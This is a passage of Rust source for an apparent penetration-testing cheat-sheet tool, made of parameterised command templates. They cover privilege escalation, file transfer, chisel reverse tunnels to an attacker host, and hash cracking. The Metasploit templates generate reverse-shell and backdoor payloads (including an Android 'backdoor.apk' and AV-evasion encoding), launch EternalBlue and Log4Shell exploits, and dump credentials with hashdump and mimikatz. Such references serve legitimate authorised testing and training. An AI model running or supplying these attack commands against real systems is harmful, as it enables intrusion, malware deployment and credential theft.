        description: "Monitor Linux processes without root",
        template: "./pspy64 -pf -i 1000",
        params: &[],
        tags: &["pspy", "cron", "monitor"],
        category: Category::Post,
    },
    Command {
        name: "Sudo Abuse",
        description: "Check sudo permissions",
        template: "sudo -l",
        params: &[],
        tags: &["sudo", "privesc"],
        category: Category::Post,
    },
    Command {
        name: "SUID Binaries",
        description: "Find SUID binaries for privilege escalation",
        template: "find / -perm -4000 -type f 2>/dev/null",
        params: &[],
        tags: &["suid", "privesc", "find"],
        category: Category::Post,
    },
    Command {
        name: "Writable passwd",
        description: "Check if /etc/passwd is writable",
        template: "ls -la /etc/passwd /etc/shadow",
        params: &[],
        tags: &["passwd", "writable", "privesc"],
        category: Category::Post,
    },
    Command {
        name: "Transfer file (Python)",
        description: "Start Python HTTP server for file transfer",
        template: "python3 -m http.server {port}",
        params: &[
            Param { key: "port", label: "Port", default: Some("8000") },
        ],
        tags: &["transfer", "http", "python"],
        category: Category::Post,
    },
    Command {
        name: "Transfer file (nc)",
        description: "Transfer file with netcat",
        template: "# Receiver: nc -lvnp {port} > {filename}\n# Sender: nc {target} {port} < {filename}",
        params: &[
            Param { key: "target", label: "Target IP", default: None },
            Param { key: "port", label: "Port", default: Some("9001") },
            Param { key: "filename", label: "Filename", default: Some("file.txt") },
        ],
        tags: &["transfer", "nc", "file"],
        category: Category::Post,
    },
    // NEW: proxychains
    Command {
        name: "Proxychains - Nmap",
        description: "Run nmap through proxy",
        template: "proxychains nmap -sT -Pn {target}",
        params: &[Param { key: "target", label: "Target IP", default: None }],
        tags: &["proxychains", "nmap", "pivot"],
        category: Category::Post,
    },
    Command {
        name: "Proxychains - SSH",
        description: "SSH through proxy",
        template: "proxychains ssh {user}@{target}",
        params: &[
            Param { key: "target", label: "Target IP", default: None },
            Param { key: "user", label: "Username", default: Some("root") },
        ],
        tags: &["proxychains", "ssh", "pivot"],
        category: Category::Post,
    },
    // NEW: chisel
    Command {
        name: "Chisel - Server",
        description: "Start chisel server with reverse support",
        template: "chisel server -p {port} --reverse",
        params: &[Param { key: "port", label: "Server port", default: Some("8080") }],
        tags: &["chisel", "server", "tunnel"],
        category: Category::Post,
    },
    Command {
        name: "Chisel - Client Reverse",
        description: "Reverse tunnel local port to attacker",
        template: "chisel client http://{lhost}:{port} R:{local_port}:127.0.0.1:{remote_port}",
        params: &[
            Param { key: "lhost", label: "Attacker IP", default: None },
            Param { key: "port", label: "Server port", default: Some("8080") },
            Param { key: "local_port", label: "Local port to expose", default: Some("8080") },
            Param { key: "remote_port", label: "Remote port on attacker", default: Some("8080") },
        ],
        tags: &["chisel", "client", "reverse", "tunnel"],
        category: Category::Post,
    },
    Command {
        name: "Chisel - SOCKS Proxy",
        description: "Create SOCKS5 proxy through chisel",
        template: "chisel client http://{lhost}:{port} socks",
        params: &[
            Param { key: "lhost", label: "Attacker IP", default: None },
            Param { key: "port", label: "Server port", default: Some("8080") },
        ],
        tags: &["chisel", "socks", "proxy", "pivot"],
        category: Category::Post,
    },
];

// ─── CRYPTO / CRACKING ───────────────────────────────────────────────────

pub const CRYPTO_COMMANDS: &[Command] = &[
    Command {
        name: "John — crack hash",
        description: "Crack password hash with John",
        template: "john --wordlist={wordlist} {hashfile}",
        params: &[
            Param { key: "hashfile", label: "Hash file", default: Some("hashes.txt") },
            Param { key: "wordlist", label: "Wordlist", default: Some("/usr/share/wordlists/rockyou.txt") },
        ],
        tags: &["john", "crack", "hash"],
        category: Category::Crypto,
    },
    Command {
        name: "John — show cracked",
        description: "Show cracked passwords",
        template: "john --show {hashfile}",
        params: &[
            Param { key: "hashfile", label: "Hash file", default: Some("hashes.txt") },
        ],
        tags: &["john", "show", "cracked"],
        category: Category::Crypto,
    },
    Command {
        name: "Hashcat — crack",
        description: "Crack with hashcat (GPU)",
        template: "hashcat -m {hashmode} -a 0 {hashfile} {wordlist}",
        params: &[
            Param { key: "hashmode", label: "Hash mode (0=MD5, 100=SHA1, etc)", default: Some("0") },
            Param { key: "hashfile", label: "Hash file", default: Some("hashes.txt") },
            Param { key: "wordlist", label: "Wordlist", default: Some("/usr/share/wordlists/rockyou.txt") },
        ],
        tags: &["hashcat", "gpu", "crack"],
        category: Category::Crypto,
    },
    Command {
        name: "Base64 decode",
        description: "Decode base64 string",
        template: "echo '{b64}' | base64 -d",
        params: &[
            Param { key: "b64", label: "Base64 string", default: None },
        ],
        tags: &["base64", "decode"],
        category: Category::Crypto,
    },
    Command {
        name: "Base64 encode",
        description: "Encode to base64",
        template: "echo -n '{text}' | base64",
        params: &[
            Param { key: "text", label: "Text to encode", default: None },
        ],
        tags: &["base64", "encode"],
        category: Category::Crypto,
    },
    Command {
        name: "URL decode",
        description: "URL-decode string",
        template: "python3 -c \"import urllib.parse; print(urllib.parse.unquote('{url}'))\"",
        params: &[
            Param { key: "url", label: "URL-encoded string", default: None },
        ],
        tags: &["url", "decode"],
        category: Category::Crypto,
    },
    Command {
        name: "Generate wordlist (crunch)",
        description: "Generate custom wordlist with crunch",
        template: "crunch {min} {max} {charset} -o {output}",
        params: &[
            Param { key: "min", label: "Min length", default: Some("4") },
            Param { key: "max", label: "Max length", default: Some("6") },
            Param { key: "charset", label: "Character set", default: Some("abc123") },
            Param { key: "output", label: "Output file", default: Some("wordlist.txt") },
        ],
        tags: &["crunch", "wordlist", "generate"],
        category: Category::Crypto,
    },
    // NEW: openssl
    Command {
        name: "OpenSSL - Connect TLS",
        description: "Connect and inspect TLS",
        template: "openssl s_client -connect {target}:{port}",
        params: &[
            Param { key: "target", label: "Target host", default: None },
            Param { key: "port", label: "Port", default: Some("443") },
        ],
        tags: &["openssl", "tls", "connect"],
        category: Category::Crypto,
    },
    Command {
        name: "OpenSSL - Get Certificate",
        description: "Dump certificate details",
        template: "echo | openssl s_client -connect {target}:{port} 2>/dev/null | openssl x509 -noout -text",
        params: &[
            Param { key: "target", label: "Target host", default: None },
            Param { key: "port", label: "Port", default: Some("443") },
        ],
        tags: &["openssl", "cert", "x509"],
        category: Category::Crypto,
    },
    Command {
        name: "OpenSSL - Generate Hash",
        description: "Hash text with OpenSSL",
        template: "echo -n '{text}' | openssl dgst -{algorithm}",
        params: &[
            Param { key: "text", label: "Text to hash", default: None },
            Param { key: "algorithm", label: "Algorithm (sha256, md5, etc)", default: Some("sha256") },
        ],
        tags: &["openssl", "hash", "digest"],
        category: Category::Crypto,
    },
];

// ─── Registry ─────────────────────────────────────────────────────────────

pub fn get_commands(category: &Category) -> &'static [Command] {
    match category {
        Category::Recon => RECON_COMMANDS,
        Category::Web => WEB_COMMANDS,
        Category::Smb => SMB_COMMANDS,
        Category::Sqli => SQLI_COMMANDS,
        Category::Shells => SHELL_COMMANDS,
        Category::Cve => CVE_COMMANDS,
        Category::Hydra => HYDRA_COMMANDS,
        Category::Post => POST_COMMANDS,
        Category::Crypto => CRYPTO_COMMANDS,
        Category::Metasploit => MSF_COMMANDS,
    }
}

pub fn resolve_template(template: &str, params: &std::collections::HashMap<String, String>) -> String {
    let mut result = template.to_string();
    for (k, v) in params {
        result = result.replace(&format!("{{{}}}", k), v);
    }
    result
}
// ─── METASPLOIT ────────────────────────────────────────────────────────────

pub const MSF_COMMANDS: &[Command] = &[
    // --- Multi-handler (catch shells) ---
    Command {
        name: "MSF - Multi Handler",
        description: "Catch reverse shells (set payload manually)",
        template: "msfconsole -q -x 'use exploit/multi/handler; set PAYLOAD {payload}; set LHOST {lhost}; set LPORT {lport}; run'",
        params: &[
            Param { key: "payload", label: "Payload (linux/x64/shell_reverse_tcp)", default: Some("linux/x64/shell_reverse_tcp") },
            Param { key: "lhost", label: "Your IP (LHOST)", default: None },
            Param { key: "lport", label: "Your port (LPORT)", default: Some("4444") },
        ],
        tags: &["msf", "handler", "catch"],
        category: Category::Metasploit,
    },
    Command {
        name: "MSF - Meterpreter Handler",
        description: "Catch Meterpreter reverse TCP",
        template: "msfconsole -q -x 'use exploit/multi/handler; set PAYLOAD windows/x64/meterpreter/reverse_tcp; set LHOST {lhost}; set LPORT {lport}; run'",
        params: &[
            Param { key: "lhost", label: "Your IP (LHOST)", default: None },
            Param { key: "lport", label: "Your port (LPORT)", default: Some("4444") },
        ],
        tags: &["msf", "meterpreter", "handler"],
        category: Category::Metasploit,
    },
    // --- Payload generation ---
    Command {
        name: "MSFvenom - Linux ELF (staged)",
        description: "Linux x64 staged reverse shell ELF",
        template: "msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST={lhost} LPORT={lport} -f elf -o {output}",
        params: &[
            Param { key: "lhost", label: "Your IP (LHOST)", default: None },
            Param { key: "lport", label: "Your port (LPORT)", default: Some("4444") },
            Param { key: "output", label: "Output file", default: Some("shell.elf") },
        ],
        tags: &["msfvenom", "linux", "elf", "staged"],
        category: Category::Metasploit,
    },
    Command {
        name: "MSFvenom - Windows EXE (staged)",
        description: "Windows x64 staged Meterpreter EXE",
        template: "msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST={lhost} LPORT={lport} -f exe -o {output}",
        params: &[
            Param { key: "lhost", label: "Your IP (LHOST)", default: None },
            Param { key: "lport", label: "Your port (LPORT)", default: Some("4444") },
            Param { key: "output", label: "Output file", default: Some("shell.exe") },
        ],
        tags: &["msfvenom", "windows", "exe", "staged"],
        category: Category::Metasploit,
    },
    Command {
        name: "MSFvenom - PHP Meterpreter",
        description: "PHP Meterpreter payload for web upload",
        template: "msfvenom -p php/meterpreter/reverse_tcp LHOST={lhost} LPORT={lport} -f raw -o {output}",
        params: &[
            Param { key: "lhost", label: "Your IP (LHOST)", default: None },
            Param { key: "lport", label: "Your port (LPORT)", default: Some("4444") },
            Param { key: "output", label: "Output file", default: Some("shell.php") },
        ],
        tags: &["msfvenom", "php", "webshell"],
        category: Category::Metasploit,
    },
    Command {
        name: "MSFvenom - JSP War",
        description: "JSP WAR for Tomcat upload",
        template: "msfvenom -p java/jsp_shell_reverse_tcp LHOST={lhost} LPORT={lport} -f war -o {output}",
        params: &[
            Param { key: "lhost", label: "Your IP (LHOST)", default: None },
            Param { key: "lport", label: "Your port (LPORT)", default: Some("4444") },
            Param { key: "output", label: "Output file", default: Some("shell.war") },
        ],
        tags: &["msfvenom", "jsp", "war", "tomcat"],
        category: Category::Metasploit,
    },
    Command {
        name: "MSFvenom - Android APK",
        description: "Android Meterpreter APK backdoor",
        template: "msfvenom -p android/meterpreter/reverse_tcp LHOST={lhost} LPORT={lport} -o {output}",
        params: &[
            Param { key: "lhost", label: "Your IP (LHOST)", default: None },
            Param { key: "lport", label: "Your port (LPORT)", default: Some("4444") },
            Param { key: "output", label: "Output file", default: Some("backdoor.apk") },
        ],
        tags: &["msfvenom", "android", "apk", "mobile"],
        category: Category::Metasploit,
    },
    Command {
        name: "MSFvenom - Python",
        description: "Python Meterpreter payload",
        template: "msfvenom -p python/meterpreter/reverse_tcp LHOST={lhost} LPORT={lport} -f raw -o {output}",
        params: &[
            Param { key: "lhost", label: "Your IP (LHOST)", default: None },
            Param { key: "lport", label: "Your port (LPORT)", default: Some("4444") },
            Param { key: "output", label: "Output file", default: Some("shell.py") },
        ],
        tags: &["msfvenom", "python", "meterpreter"],
        category: Category::Metasploit,
    },
    Command {
        name: "MSFvenom - Encoded Shikata",
        description: "Encoded Windows payload (bypass AV)",
        template: "msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST={lhost} LPORT={lport} -e x64/shikata_ga_nai -i {iterations} -f exe -o {output}",
        params: &[
            Param { key: "lhost", label: "Your IP (LHOST)", default: None },
            Param { key: "lport", label: "Your port (LPORT)", default: Some("4444") },
            Param { key: "iterations", label: "Encoding iterations", default: Some("10") },
            Param { key: "output", label: "Output file", default: Some("encoded.exe") },
        ],
        tags: &["msfvenom", "encode", "shikata", "av-evasion"],
        category: Category::Metasploit,
    },
    // --- Exploits ---
    Command {
        name: "MSF - EternalBlue",
        description: "MS17-010 SMB RCE (check first!)",
        template: "msfconsole -q -x 'use exploit/windows/smb/ms17_010_eternalblue; set RHOSTS {target}; set PAYLOAD windows/x64/meterpreter/reverse_tcp; set LHOST {lhost}; set LPORT {lport}; run'",
        params: &[
            Param { key: "target", label: "Target IP", default: None },
            Param { key: "lhost", label: "Your IP (LHOST)", default: None },
            Param { key: "lport", label: "Your port (LPORT)", default: Some("4444") },
        ],
        tags: &["msf", "eternalblue", "ms17-010", "smb"],
        category: Category::Metasploit,
    },
    Command {
        name: "MSF - Log4j",
        description: "Log4Shell JNDI exploit (check target first)",
        template: "msfconsole -q -x 'use exploit/multi/http/log4shell_header_injection; set RHOSTS {target}; set RPORT {port}; set PAYLOAD java/meterpreter/reverse_tcp; set LHOST {lhost}; set LPORT {lport}; run'",
        params: &[
            Param { key: "target", label: "Target IP", default: None },
            Param { key: "port", label: "Target port", default: Some("8080") },
            Param { key: "lhost", label: "Your IP (LHOST)", default: None },
            Param { key: "lport", label: "Your port (LPORT)", default: Some("4444") },
        ],
        tags: &["msf", "log4j", "log4shell", "jndi"],
        category: Category::Metasploit,
    },
    Command {
        name: "MSF - Tomcat Manager Upload",
        description: "Deploy WAR via Tomcat manager",
        template: "msfconsole -q -x 'use exploit/multi/http/tomcat_mgr_upload; set RHOSTS {target}; set RPORT {port}; set HttpUsername {user}; set HttpPassword {pass}; set PAYLOAD java/meterpreter/reverse_tcp; set LHOST {lhost}; set LPORT {lport}; run'",
        params: &[
            Param { key: "target", label: "Target IP", default: None },
            Param { key: "port", label: "Tomcat port", default: Some("8080") },
            Param { key: "user", label: "Manager username", default: Some("tomcat") },
            Param { key: "pass", label: "Manager password", default: Some("tomcat") },
            Param { key: "lhost", label: "Your IP (LHOST)", default: None },
            Param { key: "lport", label: "Your port (LPORT)", default: Some("4444") },
        ],
        tags: &["msf", "tomcat", "war", "upload"],
        category: Category::Metasploit,
    },
    // --- Auxiliaries ---
    Command {
        name: "MSF - SMB Version",
        description: "Enumerate SMB version",
        template: "msfconsole -q -x 'use auxiliary/scanner/smb/smb_version; set RHOSTS {target}; run; exit'",
        params: &[Param { key: "target", label: "Target IP/range", default: None }],
        tags: &["msf", "smb", "version", "aux"],
        category: Category::Metasploit,
    },
    Command {
        name: "MSF - SSH Login Check",
        description: "Test SSH credentials with MSF",
        template: "msfconsole -q -x 'use auxiliary/scanner/ssh/ssh_login; set RHOSTS {target}; set USERNAME {user}; set PASSWORD {pass}; run; exit'",
        params: &[
            Param { key: "target", label: "Target IP", default: None },
            Param { key: "user", label: "Username", default: Some("root") },
            Param { key: "pass", label: "Password", default: Some("password") },
        ],
        tags: &["msf", "ssh", "login", "aux"],
        category: Category::Metasploit,
    },
    Command {
        name: "MSF - MySQL Login",
        description: "Brute MySQL with MSF",
        template: "msfconsole -q -x 'use auxiliary/scanner/mysql/mysql_login; set RHOSTS {target}; set USERNAME {user}; set PASS_FILE {passfile}; run; exit'",
        params: &[
            Param { key: "target", label: "Target IP", default: None },
            Param { key: "user", label: "Username", default: Some("root") },
            Param { key: "passfile", label: "Password file", default: Some("/usr/share/wordlists/rockyou.txt") },
        ],
        tags: &["msf", "mysql", "brute", "aux"],
        category: Category::Metasploit,
    },
    // --- Post-exploitation ---
    Command {
        name: "MSF - Hashdump",
        description: "Dump password hashes from Meterpreter",
        template: "# In Meterpreter session:\nhashdump\n# Or:\nrun post/windows/gather/hashdump",
        params: &[],
        tags: &["msf", "hashdump", "meterpreter", "post"],
        category: Category::Metasploit,
    },
    Command {
        name: "MSF - Kiwi (mimikatz)",
        description: "Extract credentials with kiwi",
        template: "# In Meterpreter session:\nload kiwi\ncreds_all\n# Or:\nkiwi_cmd sekurlsa::logonpasswords",
        params: &[],
        tags: &["msf", "kiwi", "mimikatz", "credentials"],
        category: Category::Metasploit,
    },
    Command {
        name: "MSF - Pivot (route add)",
        description: "Add route through Meterpreter session",
        template: "# In Meterpreter:\nrun autoroute -s {subnet}\n# Then background and use socks proxy:\nuse auxiliary/server/socks_proxy; run",
        params: &[Param { key: "subnet", label: "Target subnet (e.g. 10.10.10.0/24)", default: None }],
        tags: &["msf", "pivot", "route", "socks"],
        category: Category::Metasploit,
    },
    Command {
        name: "MSF - Search Exploits",
        description: "Search MSF for modules",
        template: "msfconsole -q -x 'search {query}; exit'",
        params: &[Param { key: "query", label: "Search term (e.g. eternalblue)", default: None }],
        tags: &["msf", "search", "find"],
        category: Category::Metasploit,
    },
    // --- Resource scripts ---
    Command {
        name: "MSF - Resource Script",
        description: "Run commands from resource file",
        template: "msfconsole -q -r {resource}",
        params: &[Param { key: "resource", label: "Resource script path", default: Some("auto.rc") }],
        tags: &["msf", "resource", "script", "automation"],
        category: Category::Metasploit,
    },
];

#[cfg(test)]
mod tests {
    use super::*;
    use std::collections::HashMap;

    #[test]
    fn resolve_template_replaces_every_param() {
        let mut params = HashMap::new();
        params.insert("target".to_string(), "10.0.0.1".to_string());
        params.insert("port".to_string(), "8080".to_string());
        let out = resolve_template("curl http://{target}:{port}", &params);
        assert_eq!(out, "curl http://10.0.0.1:8080");
    }

    #[test]
    fn every_category_has_commands() {
        for category in Category::all() {
            assert!(
                !get_commands(&category).is_empty(),
                "no commands registered for {category:?}"
            );
        }
    }

    #[test]
    fn category_aliases_parse() {
        assert_eq!(Category::from_str("msf"), Some(Category::Metasploit));
        assert_eq!(Category::from_str("brute"), Some(Category::Hydra));
        assert_eq!(Category::from_str("nope"), None);
    }
}
